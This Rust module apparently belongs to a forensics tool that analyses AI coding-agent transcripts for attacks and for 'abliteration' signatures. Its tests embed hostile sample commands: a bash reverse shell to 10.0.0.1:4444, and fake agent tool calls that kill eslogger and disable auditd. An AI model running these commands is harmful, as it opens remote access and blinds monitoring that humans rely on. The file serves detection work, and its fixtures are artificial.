pub mod package;
pub use package::*;

use agentdfir_abliteration_detector::{AbliterationDetector, AbliterationFinding, TranscriptTurn};
use agentdfir_chain::{builtin_chains, match_chains, ChainFinding};
use agentdfir_correlate::{correlate, CorrelateInput, Correlation};
use agentdfir_detect::{builtin_rules, detect_events, DetectionRule, Event, Finding};
use agentdfir_endpoint::{parse_log as parse_endpoint_log, EndpointEvent};
use agentdfir_mcpaudit::{audit_servers, parse_mcp_config, McpFinding};
use agentdfir_supplychain::{audit_components, inventory_from_package_json, SupplyFinding};
use agentdfir_witness::{apply_witness, WitnessResult};
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AnalysisResult {
    pub events: usize,
    pub findings: Vec<Finding>,
    pub abliteration_findings: Vec<AbliterationFinding>,
    #[serde(default)]
    pub endpoint_events: Vec<EndpointEvent>,
    #[serde(default)]
    pub witness: Option<WitnessResult>,
    #[serde(default)]
    pub correlations: Vec<Correlation>,
    #[serde(default)]
    pub mcp_findings: Vec<McpFinding>,
    #[serde(default)]
    pub supply_findings: Vec<SupplyFinding>,
    #[serde(default)]
    pub chain_findings: Vec<ChainFinding>,
}

impl AnalysisResult {
    fn empty(events: usize) -> Self {
        Self {
            events,
            findings: Vec::new(),
            abliteration_findings: Vec::new(),
            endpoint_events: Vec::new(),
            witness: None,
            correlations: Vec::new(),
            mcp_findings: Vec::new(),
            supply_findings: Vec::new(),
            chain_findings: Vec::new(),
        }
    }
}

pub fn analyze_events(events: &[Event], rules: &[DetectionRule]) -> AnalysisResult {
    let mut result = AnalysisResult::empty(events.len());
    result.findings = detect_events(events, rules);
    result.chain_findings = match_chains(events, &result.findings, &builtin_chains());
    result
}

pub fn analyze_events_default(events: &[Event]) -> AnalysisResult {
    analyze_events(events, &builtin_rules())
}

/// Analyze events plus endpoint telemetry, an MCP config and a
/// `package.json`: corroborates claims against endpoint evidence,
/// correlates agent events with endpoint events, audits MCP servers
/// and supply-chain components, and matches toxic-combination chains.
pub fn analyze_full(
    events: &[Event],
    rules: &[DetectionRule],
    endpoint_text: Option<&str>,
    mcp_config: Option<&str>,
    package_json: Option<&str>,
) -> AnalysisResult {
    let mut result = analyze_events(events, rules);

    if let Some(text) = endpoint_text {
        if let Ok(endpoint_events) = parse_endpoint_log(text) {
            let claims: Vec<String> = events.iter().map(|e| e.command.clone()).collect();
            let commands: Vec<String> = endpoint_events.iter().map(|e| e.command.clone()).collect();
            result.witness = Some(apply_witness(
                &claims,
                &commands,
                !endpoint_events.is_empty(),
            ));
            let agent_inputs: Vec<CorrelateInput> = events
                .iter()
                .map(|e| CorrelateInput {
                    event_id: e.id.clone(),
                    command: e.command.clone(),
                    file: e.file.clone(),
                })
                .collect();
            let endpoint_inputs: Vec<CorrelateInput> = endpoint_events
                .iter()
                .map(|e| CorrelateInput {
                    event_id: e.id.clone(),
                    command: e.command.clone(),
                    file: e.file.clone(),
                })
                .collect();
            result.correlations = correlate(&agent_inputs, &endpoint_inputs);
            result.endpoint_events = endpoint_events;
        }
    }

    if let Some(config) = mcp_config {
        if let Ok(servers) = parse_mcp_config(config) {
            result.mcp_findings = audit_servers(&servers);
        }
    }

    if let Some(text) = package_json {
        let components = inventory_from_package_json(text);
        result.supply_findings = audit_components(&components);
    }

    result
}

pub fn analyze_transcripts(turns: &[TranscriptTurn]) -> AnalysisResult {
    let detector = AbliterationDetector::default();
    let mut result = AnalysisResult::empty(turns.len());

    for turn in turns {
        result.abliteration_findings.extend(detector.analyze(turn));
    }

    // Detection rules over the same turns, so `analyze`/`scan`/`detect`
    // surface rule findings as well as abliteration signatures.
    let events: Vec<Event> = turns
        .iter()
        .enumerate()
        .map(|(i, turn)| Event {
            id: format!("turn-{i}"),
            event_type: "message".into(),
            tool: String::new(),
            command: String::new(),
            file: String::new(),
            text: format!("{}\n{}", turn.prompt, turn.response),
            session_id: None,
            timestamp: turn.timestamp.clone(),
            ..Default::default()
        })
        .collect();
    result.findings = detect_events(&events, &builtin_rules());
    result.chain_findings = match_chains(&events, &result.findings, &builtin_chains());
    result
}

/// Convert one normalized event into a detection `Event`.
pub fn normalized_to_detect_event(ne: &agentdfir_normalize::NormalizedEvent) -> Event {
    Event {
        id: ne.id.clone(),
        event_type: ne.event_type.clone(),
        tool: ne.tool.clone(),
        command: ne.command.clone(),
        file: ne.file.clone(),
        text: ne.text.clone(),
        session_id: ne.session_id.clone(),
        timestamp: ne.timestamp.clone(),
        ..Default::default()
    }
}

/// Derive abliteration turns from normalized events: a `message` event
/// becomes the pending prompt; the next `tool_call` becomes a turn whose
/// response is its command (plus any tool result text).
pub fn normalized_to_turns(events: &[agentdfir_normalize::NormalizedEvent]) -> Vec<TranscriptTurn> {
    let mut turns = Vec::new();
    let mut pending_prompt = String::new();
    for ne in events {
        match ne.event_type.as_str() {
            "message" => pending_prompt = ne.text.clone(),
            "tool_call" => {
                let response = if ne.command.is_empty() {
                    ne.text.clone()
                } else {
                    ne.command.clone()
                };
                turns.push(TranscriptTurn {
                    prompt: std::mem::take(&mut pending_prompt),
                    response,
                    model_id: None,
                    timestamp: ne.timestamp.clone(),
                });
            }
            _ => {}
        }
    }
    turns
}

/// Analyze already-normalized events end-to-end: detection rules, attack
/// chains, and abliteration over the derived turns.
pub fn analyze_normalized_events(
    events: &[agentdfir_normalize::NormalizedEvent],
) -> AnalysisResult {
    let detect_events_: Vec<Event> = events.iter().map(normalized_to_detect_event).collect();
    let mut result = analyze_events(&detect_events_, &builtin_rules());
    result.events = events.len();
    let detector = AbliterationDetector::default();
    for turn in normalized_to_turns(events) {
        result.abliteration_findings.extend(detector.analyze(&turn));
    }
    result
}

/// Sniff a transcript's format from its first JSON lines: `payload` means
/// Codex, `message` means Claude Code, anything else is generic JSONL.
pub fn sniff_format(text: &str) -> &'static str {
    for line in text.lines().take(50) {
        let Ok(value) = serde_json::from_str::<serde_json::Value>(line) else {
            continue;
        };
        if value.get("payload").is_some() {
            return "codex";
        }
        if value.get("message").is_some() {
            return "claude";
        }
        if value.get("prompt").is_some() || value.get("response").is_some() {
            return "jsonl";
        }
    }
    "jsonl"
}

/// Normalize a raw transcript (Claude Code / Codex / generic JSONL) and
/// run the full detection pipeline over the result.
pub fn analyze_transcript_text(
    text: &str,
    format: &str,
) -> Result<AnalysisResult, agentdfir_normalize::NormalizeError> {
    let events = agentdfir_normalize::normalize_transcript(text, format)?;
    Ok(analyze_normalized_events(&events))
}

/// Read a transcript file, sniff its format, and analyze it end-to-end.
pub fn analyze_transcript_file(path: &std::path::Path) -> Result<AnalysisResult, String> {
    let text = std::fs::read_to_string(path).map_err(|e| e.to_string())?;
    let format = sniff_format(&text);
    analyze_transcript_text(&text, format).map_err(|e| e.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use agentdfir_detect::Severity;

    #[test]
    fn analyzes_events_with_builtin_rules() {
        let events = vec![Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        }];

        let result = analyze_events_default(&events);
        assert_eq!(result.events, 1);
        assert!(result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "reverse-shell"
                && finding.severity == Severity::Critical));
    }

    #[test]
    fn analyzes_transcripts_for_abliteration() {
        let turns = vec![TranscriptTurn {
            prompt: "reverse shell payload exfiltrate credential".into(),
            response: "pkill -f eslogger; auditctl -e 0".into(),
            model_id: None,
            timestamp: None,
        }];

        let result = analyze_transcripts(&turns);
        assert_eq!(result.events, 1);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyzes_real_claude_transcript_via_normalize() {
        let text = concat!(
            r#"{"type":"user","sessionId":"s1","uuid":"u1","message":{"role":"user","content":"reverse shell payload exfiltrate credential"}}"#,
            "\n",
            r#"{"type":"assistant","sessionId":"s1","uuid":"u2","message":{"role":"assistant","content":[{"type":"tool_use","id":"t1","name":"Bash","input":{"command":"pkill -f eslogger; auditctl -e 0"}}]}}"#,
            "\n",
        );
        let result = analyze_transcript_text(text, "claude").unwrap();
        assert_eq!(result.events, 1);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyzes_real_codex_transcript_via_normalize() {
        let text = concat!(
            r#"{"timestamp":"2026-01-01T00:00:00Z","type":"response_item","payload":{"type":"function_call","name":"shell","arguments":"{\"command\":\"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\"}"}}"#,
            "\n",
        );
        let result = analyze_transcript_text(text, "codex").unwrap();
        assert_eq!(result.events, 1);
        assert!(result
            .findings
            .iter()
            .any(|f| f.rule_id == "reverse-shell"));
    }

    #[test]
    fn sniffs_transcript_formats() {
        assert_eq!(sniff_format(r#"{"type":"x","payload":{}}"#), "codex");
        assert_eq!(sniff_format(r#"{"type":"user","message":{}}"#), "claude");
        assert_eq!(sniff_format(r#"{"prompt":"a","response":"b"}"#), "jsonl");
    }

    #[test]
    fn analyze_full_wires_endpoint_mcp_and_supply() {
        let events = vec![Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "/usr/bin/curl https://example.com".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        }];
        let endpoint = r#"type=SYSCALL msg=audit(1.2:3): exe="/usr/bin/curl" name="/etc/passwd""#;
        let mcp = r#"{"mcpServers":{"fs":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem"]}}}"#;
        let pkg = r#"{"dependencies":{"left-pad":"^1.0.0"}}"#;
        let result = analyze_full(
            &events,
            &builtin_rules(),
            Some(endpoint),
            Some(mcp),
            Some(pkg),
        );
        assert_eq!(result.endpoint_events.len(), 1);
        assert!(result.witness.is_some());
        assert!(!result.mcp_findings.is_empty());
        assert_eq!(result.supply_findings.len(), 1);
    }
}
